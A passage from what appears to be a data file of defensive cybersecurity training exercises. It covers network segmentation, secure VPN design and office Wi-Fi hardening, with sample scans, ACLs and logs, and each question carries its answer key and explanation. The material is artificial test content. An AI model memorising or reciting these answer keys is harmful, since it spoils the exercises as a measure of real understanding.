          "$ nmap -Pn -p 22,135,445,1433,3389 198.51.100.5 198.51.100.10 198.51.100.20\n\nNmap scan report for 198.51.100.5 (domain controller)\nPORT     STATE  SERVICE\n22/tcp   closed ssh\n135/tcp  open   msrpc\n445/tcp  open   microsoft-ds\n1433/tcp closed ms-sql-s\n3389/tcp open   ms-wbt-server\n\nNmap scan report for 198.51.100.10 (file server)\nPORT     STATE  SERVICE\n22/tcp   closed ssh\n135/tcp  open   msrpc\n445/tcp  open   microsoft-ds\n1433/tcp closed ms-sql-s\n3389/tcp open   ms-wbt-server\n\nNmap scan report for 198.51.100.20 (database server)\nPORT     STATE  SERVICE\n22/tcp   closed ssh\n135/tcp  open   msrpc\n445/tcp  open   microsoft-ds\n1433/tcp open   ms-sql-s\n3389/tcp open   ms-wbt-server\n\nNmap done: 3 IP addresses (3 hosts up) scanned",
      },
      {
        id: "devices",
        title: "Device list",
        kind: "table",
        body:
          "Device | Where it is today\nStaff laptops and desktops | The one office network, 192.0.2.0/24\nFile server, database server, domain controller | The same network\nSwitch, firewall and hypervisor management consoles | The same network, reachable by anyone\nVisitors' phones on the guest Wi-Fi | The same network\nDoor controllers and CCTV cameras | The same network\nPublic website (reverse proxy, app server) | The same network, with the database two cables away",
      },
      {
        id: "acl",
        title: "ACL on the switch's VLAN 10 interface (documentation addresses)",
        kind: "log",
        body:
          "ip access-list extended USERS-TO-SERVERS\n permit ip any any\n permit tcp 192.0.2.0 0.0.0.255 host 198.51.100.10 eq 445\n deny   tcp 192.0.2.0 0.0.0.255 host 198.51.100.20 eq 1433 log\n deny   ip any 198.51.100.0 0.0.0.255 log\n!\ninterface Vlan10\n ip access-group USERS-TO-SERVERS in",
      },
      {
        id: "vpn",
        title: "Current remote access rule",
        kind: "note",
        body:
          "VPN users -> 198.51.100.0/24, any port.\nSign-in: password only. Session length: until the user disconnects. Device checks: none.",
      },
    ],
    parts: [
      {
        id: "scan",
        kind: "single",
        lesson: 1,
        prompt: "Read the scan from the accounts laptop. What does it show, and why does it matter?",
        options: [
          { id: "a", label: "A user laptop can reach remote-management and database ports on servers it has no reason to use. An attacker on that laptop has a path for lateral movement." },
          { id: "b", label: "Nothing is wrong. Port 445 is open, which only means the file server is working." },
          { id: "c", label: "The perimeter firewall is misconfigured, because it let the scan through from outside." },
          { id: "d", label: "The scan proves the servers are already infected, so they must be rebuilt first." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: on a flat network every device can reach every other. The laptop can open RDP (3389) on all three servers and SQL Server (1433) on the database, which user laptops do not need. Those are the usual routes for lateral movement. The scan ran inside the network, so the perimeter firewall never sees it: this is east-west traffic.",
      },
      {
        id: "zones",
        kind: "table",
        lesson: 2,
        prompt: "Put each group of devices from the device list in the zone it belongs in.",
        columns: ["Device", "Zone"],
        rows: [
          { id: "laptops", label: "Staff laptops and desktops", cells: [{ id: "laptops", column: "Zone" }] },
          { id: "fileserver", label: "File server and database server", cells: [{ id: "fileserver", column: "Zone" }] },
          { id: "consoles", label: "Switch, firewall and hypervisor management consoles", cells: [{ id: "consoles", column: "Zone" }] },
          { id: "phones", label: "Visitors' phones on the guest Wi-Fi", cells: [{ id: "phones", column: "Zone" }] },
          { id: "cameras", label: "Door controllers and CCTV cameras", cells: [{ id: "cameras", column: "Zone" }] },
        ],
        options: [
          { id: "users", label: "Users" },
          { id: "servers", label: "Servers" },
          { id: "management", label: "Management (restricted)" },
          { id: "guest", label: "Guest (internet only)" },
          { id: "iot", label: "IoT and operational devices" },
        ],
        answer: { laptops: "users", fileserver: "servers", consoles: "management", phones: "guest", cameras: "iot" },
        explanation:
          "Lesson 2: a typical design has separate zones for users, servers, management, guests and IoT or operational devices. Management consoles go in their own restricted zone, and devices that cannot run security agents, such as cameras and door controllers, still need a segment of their own. Each zone gets its own VLAN and subnet, and the rules go where the zones meet.",
      },
      {
        id: "acl",
        kind: "single",
        lesson: 2,
        prompt: "The switch ACL above was meant to block users from the database on port 1433, yet the laptop scan still found it open. What is the cause?",
        options: [
          { id: "a", label: "ACLs cannot filter TCP ports, only whole subnets." },
          { id: "b", label: "The `log` keyword makes the deny entry inactive." },
          { id: "c", label: "`permit ip any any` is the first entry. The first match wins, so traffic is permitted before the deny entries are reached." },
          { id: "d", label: "The ACL needs an explicit deny at the end, because there is no implicit deny." },
        ],
        answer: "c",
        explanation:
          "Lesson 2: an ACL is an ordered list and the first match wins. A `permit ip any any` above the specific denies means they never match. Remove it (the implicit deny ends the list), put the narrow permits first, and keep `log` on the denies so each blocked attempt becomes a detection.",
      },
      {
        id: "dmz",
        kind: "label",
        lesson: 3,
        prompt: "Label the three numbered spots on the new design with the zone each one marks.",
        diagram: {
          title: "Public website in its own zone: internet, firewall, reverse proxy, database server and staff laptops",
          nodes: [
            { id: "internet", label: "Internet visitors", x: 12, y: 50 },
            { id: "firewall", label: "Firewall", x: 42, y: 50 },
            { id: "proxy", label: "Reverse proxy and web app", x: 76, y: 18 },
            { id: "database", label: "Database server", x: 76, y: 82 },
          ],
          links: [
            ["internet", "firewall"],
            ["firewall", "proxy"],
            ["firewall", "database"],
          ],
          spots: [
            { id: "s1", x: 12, y: 30 },
            { id: "s2", x: 76, y: 36 },
            { id: "s3", x: 76, y: 64 },
          ],
        },
        options: [
          { id: "outside", label: "Outside: the internet" },
          { id: "dmz", label: "DMZ: public-facing services" },
          { id: "inner", label: "Inner server zone: not reachable from the internet" },
          { id: "users", label: "User zone: staff laptops" },
        ],
        answer: { s1: "outside", s2: "dmz", s3: "inner" },
        explanation:
          "Lesson 3: the internet can reach the DMZ on specific ports only. The database sits in an inner zone behind the web server, reachable from the application on one port and never from the internet. A compromised DMZ host then has to cross another control to get any further.",
      },
      {
        id: "flows",
        kind: "table",
        lesson: 3,
        prompt: "Write the firewall decision for each flow in the new design. Pick the decision that fits.",
        columns: ["Flow", "Decision"],
        rows: [
          { id: "web", label: "Internet to reverse proxy, TCP 443", cells: [{ id: "web", column: "Decision" }] },
          { id: "db", label: "Internet to database server, any port", cells: [{ id: "db", column: "Decision" }] },
          { id: "dmzlan", label: "DMZ host starting a new connection to the staff network", cells: [{ id: "dmzlan", column: "Decision" }] },
          { id: "admin", label: "Admin subnet to DMZ hosts, TCP 22", cells: [{ id: "admin", column: "Decision" }] },
        ],
        options: [
          { id: "public", label: "Allow: the one public service flow" },
          { id: "denylog", label: "Deny and log: it should never be needed" },
          { id: "adminonly", label: "Allow: management from the admin subnet only" },
          { id: "any", label: "Allow: from anywhere, to keep things simple" },
        ],
        answer: { web: "public", db: "denylog", dmzlan: "denylog", admin: "adminonly" },
        explanation:
          "Lesson 3: the internet reaches the DMZ on specific ports (here 443 to the reverse proxy), never the database. The DMZ must not start new connections into the internal network, and a denied attempt from a DMZ host is a strong sign of compromise, so log it. Administration comes from the admin subnet only.",
      },
      {
        id: "zerotrust",
        kind: "multi",
        lesson: 4,
        prompt: "Priya wants VPN users to stop getting the whole server network. Which changes follow zero-trust principles? Choose all that apply.",
        options: [
          { id: "app", label: "Give each group access to the specific application and port it needs, instead of the whole server range" },
          { id: "mfa", label: "Require multi-factor authentication and a compliant managed device for the access" },
          { id: "short", label: "Use short-lived sessions that are re-checked, instead of trusting a session until the user disconnects" },
          { id: "trust", label: "Trust any device that is connected to the office network without further checks" },
          { id: "logs", label: "Log each allowed and denied request so unusual access can be investigated" },
          { id: "vpnall", label: "Keep the VPN rule as it is, because a VPN already counts as zero trust" },
        ],
        answer: ["app", "mfa", "short", "logs"],
        explanation:
          "Lesson 4: zero trust is \"never trust, always verify\". Each request is authorised using identity and device health, with least privilege and short-lived sessions, and you assume breach, so everything is logged. Network location alone proves nothing, and a VPN that gives access to everything is not zero trust.",
      },
      {
        id: "rdp",
        kind: "single",
        lesson: 5,
        prompt: "On the file server, Mei adds a Windows Defender Firewall allow rule for RDP (TCP 3389) from the admin subnet only. A test from a user laptop still connects. What is the most likely reason?",
        options: [
          { id: "a", label: "The built-in Remote Desktop rules that accept 3389 from any address are still enabled. They must be disabled for the new rule to restrict anything." },
          { id: "b", label: "Windows Defender Firewall cannot restrict traffic by source address." },
          { id: "c", label: "Allow rules also block everything else automatically, so the test result must be wrong." },
          { id: "d", label: "RDP uses UDP, so a TCP rule can never apply." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: an allow rule does not block anyone by itself. The built-in rules that accept RDP and file sharing from any address have to be disabled first (`Disable-NetFirewallRule -DisplayGroup \"Remote Desktop\"`), then the narrow rule remains the only way in. Turn on logging of blocked packets so you can see what is refused.",
      },
      {
        id: "rollout",
        kind: "order",
        lesson: 5,
        prompt: "Microsegmentation will follow in the server zone. Put the rollout in a sensible order so nothing in production breaks.",
        items: [
          { id: "enforce", label: "Switch the approved allow list to enforcement, one application at a time" },
          { id: "monitor", label: "Run in monitor mode and record the real flows between servers" },
          { id: "review", label: "Review the denied and unusual flows from the logs and adjust the rules" },
          { id: "allowlist", label: "Build the allow list from the observed flows that the application owners approve" },
          { id: "groups", label: "Write rules against labels or groups such as \"web\" and \"database\", not IP addresses" },
        ],
        answer: ["monitor", "allowlist", "groups", "enforce", "review"],
        explanation:
          "Lesson 5: start in monitor mode and record real flows, build the allow list from approved traffic, and write it against labels so it survives rebuilds. Only then enforce, one application at a time, because blocking before you understand the flows breaks applications. After that, keep reviewing flow and firewall logs: east-west monitoring matters as much as blocking.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "vpns-and-remote-access",
    slug: "secure-remote-access-for-staff",
    ticket: {
      id: "CHG-4022",
      title: "Secure Remote Access for Staff",
      priority: "Normal",
      from: "Helen Cho, Managing Director",
      request:
        "Our VPN uses shared passwords. Propose a safer remote access design that staff can still use easily.",
      requirements: [
        "Use the evidence on this page: Helen's note, the review of the current VPN, the gateway sign-in log and the staff profile.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: Working from home\n\nHi,\nAbout 30 of our 50 staff work from home two or three days a week. Everyone logs in to the VPN with the same user name and password, which was last changed when the VPN was installed. Someone told me that is a problem and that we should \"just move to WireGuard\". I would like a recommendation I can take to the board: which technology, how people prove who they are, and whether staff should send all their traffic through us. Please keep it easy for staff.\nThanks, Helen",
      },
      {
        id: "review",
        title: "Review of the current VPN gateway",
        kind: "table",
        body:
          "Setting | Current value\nGateway address | 203.0.113.10 (internet-facing)\nFirmware | Three years old, not updated since install\nVPN type | IPsec with IKEv1 aggressive mode and one pre-shared key for all staff\nFallback | PPTP still enabled for \"old laptops\"\nSign-in | One shared user name and password; no multi-factor authentication\nWhat a connected user can reach | The whole office network, 192.0.2.0/24\nManagement page | On the same public address, open to the internet\nLogs | Kept on the gateway for 3 days; nobody reads them",
      },
      {
        id: "log",
        title: "Gateway sign-in log, Tuesday 03:00 to 03:13 UTC",
        kind: "log",
        body:
          "03:04:11 VPN auth FAIL user=akhan src=198.51.100.23\n03:04:14 VPN auth FAIL user=bpatel src=198.51.100.23\n03:04:17 VPN auth FAIL user=cnguyen src=198.51.100.23\n03:04:20 VPN auth FAIL user=dwilliams src=198.51.100.23\n03:04:23 VPN auth FAIL user=elopez src=198.51.100.23\n03:04:26 VPN auth FAIL user=fmurphy src=198.51.100.23\n03:09:40 VPN auth FAIL user=dwilliams src=198.51.100.23\n03:12:02 VPN auth OK   user=dwilliams src=198.51.100.23 assigned=10.30.0.57\n03:12:40 VPN session user=dwilliams bytes_out=88112 reached=192.0.2.0/24",
      },
      {
        id: "staff",
        title: "Staff and network profile",
        kind: "note",
        body:
          "Laptops: all 50 are company-managed with disk encryption, an endpoint agent and DNS filtering.\nOffice internet: 100 Mbps, shared by all staff.\nBusiness applications: the finance application (192.0.2.10, TCP 443) and a file server (192.0.2.20) in the office; email, chat and video calls are cloud services.\nStaff on the road often use hotel and café Wi-Fi.\nBudget: modest; the IT contractor works two days a week.",
      },
    ],
    parts: [
      {
        id: "limits",
        kind: "single",
        lesson: 1,
        prompt:
          "Helen asks: \"If we have a VPN, is a staff laptop that connects to it now safe?\" What is the accurate answer?",
        options: [
          { id: "a", label: "Yes. The tunnel makes the laptop and everything it touches trusted." },
          { id: "b", label: "Yes, as long as the tunnel uses strong encryption." },
          { id: "c", label: "No. A VPN protects the traffic between the laptop and the gateway, but not the laptop itself. A user on an infected laptop gives the malware a path into the network." },
          { id: "d", label: "No. A VPN hides the user from the company, so nothing can be logged." },
        ],
        answer: "c",
        explanation:
          "Lesson 1: a VPN gives confidentiality, integrity and authentication for traffic in transit between the two ends. It does not protect the endpoint, and a connected device is not a trusted device. This is why the design also needs strong sign-in, device checks and limits on what a connected user can reach.",
      },
      {
        id: "retire",
        kind: "table",
        lesson: 2,
        prompt:
          "For each setting in the gateway review, pick what the new design should do with it.",
        columns: ["Setting", "Action"],
        rows: [
          { id: "pptp", label: "PPTP fallback for old laptops", cells: [{ id: "pptp", column: "Action" }] },
          { id: "mgmt", label: "Management page on the public address", cells: [{ id: "mgmt", column: "Action" }] },
          { id: "ikev1", label: "IKEv1 aggressive mode with one pre-shared key for all staff", cells: [{ id: "ikev1", column: "Action" }] },
          { id: "ikev2", label: "An IKEv2 or TLS 1.2+ VPN with AES-GCM and per-user credentials", cells: [{ id: "ikev2", column: "Action" }] },
        ],
        options: [
          { id: "retire", label: "Retire it" },
          { id: "restrict", label: "Keep it but restrict it to a management network" },
          { id: "adopt", label: "Adopt it" },
          { id: "keep", label: "Leave it as it is" },
        ],
        answer: { pptp: "retire", mgmt: "restrict", ikev1: "retire", ikev2: "adopt" },
        explanation:
          "Lesson 2: PPTP is broken, and IKEv1 aggressive mode with a pre-shared key shared by many users is weak and should be retired. The management interface must not sit on the same public address as the VPN service. Both IPsec and TLS VPNs are sound when configured with modern versions, strong ciphers such as AES-GCM and a credential for each user.",
      },
      {
        id: "family",
        kind: "single",
        lesson: 2,
        prompt:
          "Staff on hotel and café Wi-Fi often cannot connect because the network blocks the ports IPsec needs. Which fact about VPN families helps most here?",
        options: [
          { id: "a", label: "A TLS VPN normally uses TCP 443, which is almost always open, so it works from networks that block other ports." },
          { id: "b", label: "IPsec uses TCP 443 and passes every network." },
          { id: "c", label: "A TLS VPN always needs UDP 4500 open to get through NAT." },
          { id: "d", label: "No VPN can be made to work on hotel networks." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a TLS VPN uses the same protocol as HTTPS, normally on TCP 443, so it passes networks that block other ports. IPsec uses UDP 500, and UDP 4500 through NAT, with ESP (IP protocol 50). WireGuard also uses a single UDP port, so on networks that allow only web traffic it can still be blocked.",
      },
      {
        id: "wgfacts",
        kind: "table",
        lesson: 3,
        prompt:
          "Helen was told to \"just move to WireGuard\". For each item, say whether WireGuard itself provides it or a product around it must add it.",
        columns: ["Item", "Where it comes from"],
        rows: [
          { id: "ciphers", label: "Fixed modern cryptography with no cipher negotiation, so no downgrade to a weak option", cells: [{ id: "ciphers", column: "Where it comes from" }] },
          { id: "login", label: "Per-user sign-in with MFA", cells: [{ id: "login", column: "Where it comes from" }] },
          { id: "posture", label: "Checks that the laptop is encrypted and patched", cells: [{ id: "posture", column: "Where it comes from" }] },
          { id: "peers", label: "Identifying a device by its public key", cells: [{ id: "peers", column: "Where it comes from" }] },
        ],
        options: [
          { id: "builtin", label: "Built into WireGuard" },
          { id: "added", label: "Must be added by a product or process around it" },
          { id: "firewall", label: "Provided by the gateway's firewall rules" },
          { id: "unneeded", label: "Not needed for remote access" },
        ],
        answer: { ciphers: "builtin", login: "added", posture: "added", peers: "builtin" },
        explanation:
          "Lesson 3: WireGuard has fixed cryptography and identifies a peer by its public key. User login, MFA, group policy and device checks are not part of WireGuard: commercial and open-source products add them. Treating bare WireGuard as a complete remote access solution is a common mistake, because key distribution, revocation, MFA and logging all need a plan.",
      },
      {
        id: "allowed",
        kind: "single",
        lesson: 3,
        prompt:
          "If the firm uses WireGuard, Helen's laptop is given the tunnel address 10.20.0.11. Which AllowedIPs value for her peer entry on the gateway is correct?",
        options: [
          { id: "a", label: "AllowedIPs = 0.0.0.0/0" },
          { id: "b", label: "AllowedIPs = 10.20.0.0/24" },
          { id: "c", label: "AllowedIPs = 192.0.2.0/24" },
          { id: "d", label: "AllowedIPs = 10.20.0.11/32" },
        ],
        answer: "d",
        explanation:
          "Lesson 3: on the gateway, AllowedIPs is a filter for the source addresses a peer may use as well as a routing entry. A /32 limits this peer to its own tunnel address. 0.0.0.0/0 would let the peer claim any source address, and a whole subnet would let it claim another user's address. Pair the tunnel with firewall rules so a remote peer reaches only the intended server.",
      },
      {
        id: "controls",
        kind: "multi",
        lesson: 4,
        prompt:
          "Which controls belong in the new sign-in design? Choose all that apply.",
        options: [
          { id: "ids", label: "A personal account for each person, tied to the central identity system" },
          { id: "mfa", label: "MFA for every remote user, preferring phishing-resistant methods and number matching for push prompts" },
          { id: "posture", label: "A device check at connection: managed, encrypted, patched and running endpoint protection" },
          { id: "admin", label: "MFA for administrators only, because they hold the most access" },
          { id: "local", label: "A built-in local gateway account kept outside the MFA policy as a backup" },
          { id: "shared", label: "One shared account kept for contractors" },
        ],
        answer: ["ids", "mfa", "posture"],
        explanation:
          "Lesson 4: remote access needs an individual identity so logs show who connected and one person's access can be removed, MFA for every remote login, and a device posture check. Turning on MFA for administrators only, leaving local gateway accounts outside the policy and keeping shared accounts are all listed as common mistakes.",
      },
      {
        id: "logread",
        kind: "single",
        lesson: 4,
        prompt:
          "What does the sign-in log show, and what does it mean?",
        options: [
          { id: "a", label: "Several users failed once each from one outside address, then one account succeeded from the same address at 03:12. That looks like password guessing across many accounts that ended in a successful login, so treat the account as compromised." },
          { id: "b", label: "One user mistyped a password a few times and then signed in. This is normal." },
          { id: "c", label: "The VPN is rejecting all users, so the gateway is down." },
          { id: "d", label: "A user connected from two distant places within minutes, which proves the user travels often." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: many users failing from one address is the pattern of password spraying, and a success from that same address straight after is a sign of stolen or guessed credentials. With a shared password and no MFA, nothing stops it. Rate limiting, lockout and MFA on the gateway slow this down, and per-user accounts show who was affected.",
      },
      {
        id: "tunnel",
        kind: "single",
        lesson: 5,
        prompt:
          "Helen asks whether staff should send all their traffic through the office. Using the staff profile, which recommendation fits best?",
        options: [
          { id: "a", label: "Full tunnel for everything, so every video call goes through the office connection." },
          { id: "b", label: "Split tunnel with controls: send the office ranges through the tunnel, let trusted cloud services go direct, and rely on the endpoint agent, DNS filtering and host firewall on the managed laptops. Decide DNS on purpose." },
          { id: "c", label: "Split tunnel with no other controls, because it is the fastest." },
          { id: "d", label: "No tunnel at all: publish the finance application and file server directly on the internet." },
        ],
        answer: "b",
        explanation:
          "Lesson 5: a full tunnel would put every video call and cloud service on a shared 100 Mbps connection. Split tunnelling saves that bandwidth but leaves the direct traffic uninspected, so it needs other controls on the device. Here all 50 laptops are managed and run an endpoint agent and DNS filtering, so a split tunnel with controls is reasonable. DNS needs its own decision, so internal names resolve and DNS filtering is not bypassed.",
      },
      {
        id: "logfields",
        kind: "multi",
        lesson: 5,
        prompt:
          "Which items should the gateway record for each connection and send to the central log platform? Choose all that apply.",
        options: [
          { id: "user", label: "The user and the device" },
          { id: "src", label: "The source public address and the assigned VPN address" },
          { id: "times", label: "Start and end time, and bytes transferred" },
          { id: "result", label: "The result of authentication and device checks" },
          { id: "passwords", label: "The password each user typed" },
          { id: "browsing", label: "A copy of each page the user views on personal sites" },
        ],
        answer: ["user", "src", "times", "result"],
        explanation:
          "Lesson 5: record the user, device, source public address, assigned VPN address, start and end time, bytes transferred and the result of authentication and posture checks, send them to the SIEM and alert on suspicious patterns, such as a login from a country with no staff. Never log passwords. Logs also need an owner, because logs nobody reads do not help.",
      },
      {
        id: "leaver",
        kind: "order",
        lesson: 5,
        prompt:
          "A staff member leaves today. Put the steps in the order that removes their remote access and proves it worked.",
        items: [
          { id: "test", label: "Test that the old account cannot reconnect" },
          { id: "remove", label: "Remove the laptop's certificate or WireGuard public key from the gateway" },
          { id: "session", label: "End any active VPN session for the user" },
          { id: "disable", label: "Disable the user's identity in the central directory" },
        ],
        answer: ["disable", "session", "remove", "test"],
        explanation:
          "Lesson 5: disabling the identity is the first step, because it stops new sign-ins. Disabling an account does not always end an active session, so end that next, then remove the device credential so a stored key or certificate cannot be reused, and finally test it. Not testing revocation leaves a gap.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "wi-fi-defence",
    slug: "secure-the-office-wi-fi",
    ticket: {
      id: "CHG-4024",
      title: "Secure the Office Wi-Fi",
      priority: "Normal",
      from: "Rita Gomez - Finance Manager",
      request:
        "The Wi-Fi uses one shared password that everyone knows. Make it safer and add a guest network.",
      requirements: [
        "Use the evidence on this page: Rita's email, the wireless inventory, the controller scan and the wired-port finding.",
        "Complete all eleven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "email",
        title: "Rita's email",
        kind: "email",
        body:
          "Subject: Wi-Fi password\n\nHi,\nThe office Wi-Fi password is on a sticky note in the kitchen and at least two people who left last year still know it. Can we make it safer? We also have visitors every week who ask for the password, and I would like them kept away from the finance shares. Our printer is in the meeting room and I do not want to break it.\nOne more thing: someone said there is a second 'OfficeWiFi' showing up near the meeting room.\nThanks, Rita",
      },
      {
        id: "inventory",
        title: "Wireless inventory (from the controller)",
        kind: "table",
        body:
          "SSID | Security | Used by | VLAN\nOfficeWiFi | WPA2-Personal (AES), one shared passphrase of 9 characters; WPS enabled on every AP; PMF optional | All staff laptops and phones | 10 (same as the wired office network)\nNote | Every managed laptop supports WPA3 and 802.1X, is domain-joined and already receives certificates from the internal certificate authority through Group Policy | |\nNote | Two Network Policy Server (RADIUS) servers exist, linked to Active Directory | |",
      },
      {
        id: "scan",
        title: "Controller scan of the building",
        kind: "table",
        body:
          "BSSID | SSID | Channel | Signal | In approved inventory | Seen on the wired network\n00:00:5E:00:53:11 | OfficeWiFi | 36 | -48 dBm | Yes | Yes, managed AP\n00:00:5E:00:53:A7 | OfficeWiFi | 36 | -41 dBm (meeting room) | No | No\n00:00:5E:00:53:C3 | Meet-Room-Net | 6 | -52 dBm (meeting room) | No | Yes, MAC in switch table, port Gi1/0/14\n00:00:5E:00:53:E0 | CafeNextDoor | 11 | -83 dBm | No | No",
      },
    ],
    parts: [
      {
        id: "mode",
        kind: "single",
        lesson: 2,
        prompt: "Every staff laptop supports WPA3 and 802.1X, and two RADIUS servers exist. Which security mode should the staff SSID use?",
        options: [
          { id: "a", label: "WPA2-Personal with a longer passphrase, because it is still widely deployed." },
          { id: "b", label: "WPA3-Enterprise, so each user has their own credentials instead of one shared passphrase." },
          { id: "c", label: "An open network with a captive portal, since the traffic is already protected by HTTPS." },
          { id: "d", label: "WPA2 with TKIP, so older devices keep working." },
        ],
        answer: "b",
        explanation:
          "Lesson 2: choose the strongest mode every device on the SSID can use, in the order WPA3-Enterprise, WPA2-Enterprise, WPA3-Personal, WPA2-Personal. A shared passphrase cannot tell users apart or be revoked for one person. TKIP is deprecated and an open network has no encryption.",
      },
      {
        id: "settings",
        kind: "table",
        lesson: 2,
        prompt: "Set the access point controls from the inventory. Pick the setting for each.",
        columns: ["Control", "Setting"],
        rows: [
          { id: "pmf", label: "Protected Management Frames (PMF)", cells: [{ id: "pmf", column: "Setting" }] },
          { id: "tkip", label: "WEP and WPA with TKIP", cells: [{ id: "tkip", column: "Setting" }] },
          { id: "wps", label: "WPS PIN pairing", cells: [{ id: "wps", column: "Setting" }] },
        ],
        options: [
          { id: "required", label: "Required" },
          { id: "off", label: "Disabled" },
          { id: "optional", label: "Optional" },
          { id: "default", label: "Leave at the AP default" },
        ],
        answer: { pmf: "required", tkip: "off", wps: "off" },
        explanation:
          "Lesson 2: PMF protects against forged deauthentication frames and is required by WPA3, WEP and TKIP are broken or deprecated and belong on no network, and the WPS PIN has a design flaw that allows it to be guessed, so WPS is switched off on every AP.",
      },
      {
        id: "roles",
        kind: "table",
        lesson: 3,
        prompt: "Name each role in the 802.1X design for staff Wi-Fi.",
        columns: ["Role", "Device"],
        rows: [
          { id: "supplicant", label: "Supplicant", cells: [{ id: "supplicant", column: "Device" }] },
          { id: "authenticator", label: "Authenticator", cells: [{ id: "authenticator", column: "Device" }] },
          { id: "server", label: "Authentication server", cells: [{ id: "server", column: "Device" }] },
        ],
        options: [
          { id: "laptop", label: "The staff laptop" },
          { id: "ap", label: "The access point" },
          { id: "nps", label: "The RADIUS server (NPS)" },
          { id: "fw", label: "The guest firewall" },
        ],
        answer: { supplicant: "laptop", authenticator: "ap", server: "nps" },
        explanation:
          "Lesson 3: the client is the supplicant, the AP (or a switch port) is the authenticator that passes EAP messages along, and the RADIUS server is the authentication server that decides. The AP does not decide whether the user may join.",
      },
      {
        id: "eap",
        kind: "single",
        lesson: 3,
        prompt: "The laptops already get certificates from the internal certificate authority through Group Policy. Which EAP method fits best?",
        options: [
          { id: "a", label: "PEAP with MSCHAPv2, with users told to choose \"connect anyway\" if a certificate warning appears." },
          { id: "b", label: "EAP-TLS, because both sides present certificates, which resists stolen passwords, and the certificates can already be issued and managed." },
          { id: "c", label: "No EAP at all; the AP checks a list of allowed MAC addresses." },
          { id: "d", label: "EAP-TLS, but with every laptop sharing one client certificate." },
        ],
        answer: "b",
        explanation:
          "Lesson 3: EAP-TLS is the strongest option and needs a way to issue and manage client certificates, which this office already has. PEAP depends on clients checking the server certificate, so telling users to accept a warning defeats it, and a MAC allow list is not real security.",
      },
      {
        id: "radius",
        kind: "multi",
        lesson: 3,
        prompt: "Which design choices belong in the 802.1X rollout? Choose all that apply.",
        options: [
          { id: "validate", label: "Push a wireless policy that names the trusted CA and the RADIUS server name, so clients validate the server certificate" },
          { id: "secret", label: "Use a long random RADIUS shared secret for each AP or group of APs" },
          { id: "two", label: "Run two RADIUS servers so one failure does not lock everyone out" },
          { id: "logs", label: "Send the RADIUS logs to the central log store" },
          { id: "anycert", label: "Let users accept any server certificate if a prompt appears" },
          { id: "samesecret", label: "Use one RADIUS shared secret on every AP and never change it" },
        ],
        answer: ["validate", "secret", "two", "logs"],
        explanation:
          "Lesson 3: clients must validate the RADIUS server certificate against a named server, secrets should be long, random and not shared forever, a single RADIUS server is a single point of failure, and RADIUS logs show who authenticated and why a login failed. Accepting any certificate lets a fake AP collect credentials.",
      },
      {
        id: "scanclass",
        kind: "table",
        lesson: 4,
        prompt: "Classify each access point in the controller scan against the approved inventory.",
        columns: ["BSSID", "Classification"],
        rows: [
          { id: "a7", label: "00:00:5E:00:53:A7 (OfficeWiFi, not approved, not on the wired network)", cells: [{ id: "a7", column: "Classification" }] },
          { id: "c3", label: "00:00:5E:00:53:C3 (Meet-Room-Net, not approved, on switch port Gi1/0/14)", cells: [{ id: "c3", column: "Classification" }] },
          { id: "e0", label: "00:00:5E:00:53:E0 (CafeNextDoor, weak signal, not on the wired network)", cells: [{ id: "e0", column: "Classification" }] },
          { id: "n11", label: "00:00:5E:00:53:11 (OfficeWiFi, in the inventory, managed AP)", cells: [{ id: "n11", column: "Classification" }] },
        ],
        options: [
          { id: "twin", label: "Possible evil twin" },
          { id: "rogue", label: "Rogue access point" },
          { id: "neighbour", label: "Neighbouring network" },
          { id: "approved", label: "Approved access point" },
        ],
        answer: { a7: "twin", c3: "rogue", e0: "neighbour", n11: "approved" },
        explanation:
          "Lesson 4: the same SSID from a BSSID that is not in the inventory needs investigating as a possible evil twin. An unapproved AP whose MAC address appears in the switch table is attached to your network, which makes it a rogue access point. A different SSID with a weak signal and no wired link is most likely a neighbour's.",
      },
      {
        id: "response",
        kind: "order",
        lesson: 4,
        prompt: "Put the response to the rogue AP on switch port Gi1/0/14 in order.",
        items: [
          { id: "review", label: "Review the logs for who connected to it and reset credentials anyone may have entered" },
          { id: "port", label: "Look up the MAC address in the switch table and shut or lock down the port" },
          { id: "record", label: "Record the BSSID, the signal and where it was seen" },
          { id: "remove", label: "Find the device on the premises and remove it" },
        ],
        answer: ["record", "port", "remove", "review"],
        explanation:
          "Lesson 4: record the BSSID and location, find the wired port from the switch table and lock it down so the device stops giving access, find and remove the device, then review whether any user connected to it.",
      },
      {
        id: "detect",
        kind: "multi",
        lesson: 4,
        prompt: "Rita asks how you will keep watching for rogue and look-alike access points. Which checks should be in the plan? Choose all that apply.",
        options: [
          { id: "controller", label: "Controller reports listing APs it sees that are not its own, and any flagged on the wired network" },
          { id: "wips", label: "Wireless intrusion prevention sensors that scan every channel" },
          { id: "wired", label: "Wired-side checks: unknown devices in switch MAC tables or DHCP logs, and control on unused wall ports" },
          { id: "walk", label: "Regular walk-throughs comparing the BSSIDs seen against the approved inventory" },
          { id: "hide", label: "Hide the SSID so outsiders cannot find the network" },
          { id: "macs", label: "Use a MAC allow list as the main protection" },
        ],
        answer: ["controller", "wips", "wired", "walk"],
        explanation:
          "Lesson 4 and Lesson 1: detection comes from the controller, WIPS sensors, wired-side checks and walk-throughs against the inventory. Hiding the SSID and MAC filtering are not real security, because both names and MAC addresses are visible in the air and easily copied.",
      },
      {
        id: "guestdesign",
        kind: "single",
        lesson: 5,
        prompt: "A colleague suggests an SSID called Guest on the existing staff network (VLAN 10) with a different passphrase. Is that a guest network?",
        options: [
          { id: "a", label: "Yes. A different name and password keep visitors out of the staff network." },
          { id: "b", label: "Yes, as long as the password is changed every week." },
          { id: "c", label: "No. Separation must be enforced by the firewall or router, with its own VLAN and subnet, not by the SSID name." },
          { id: "d", label: "No. Guests should simply be given the staff passphrase and trusted." },
        ],
        answer: "c",
        explanation:
          "Lesson 5: a different name on the same VLAN is not a guest network. A guest network has its own VLAN and IP range, with firewall rules that allow the internet and block everything inside the organisation.",
      },
      {
        id: "guestrules",
        kind: "table",
        lesson: 5,
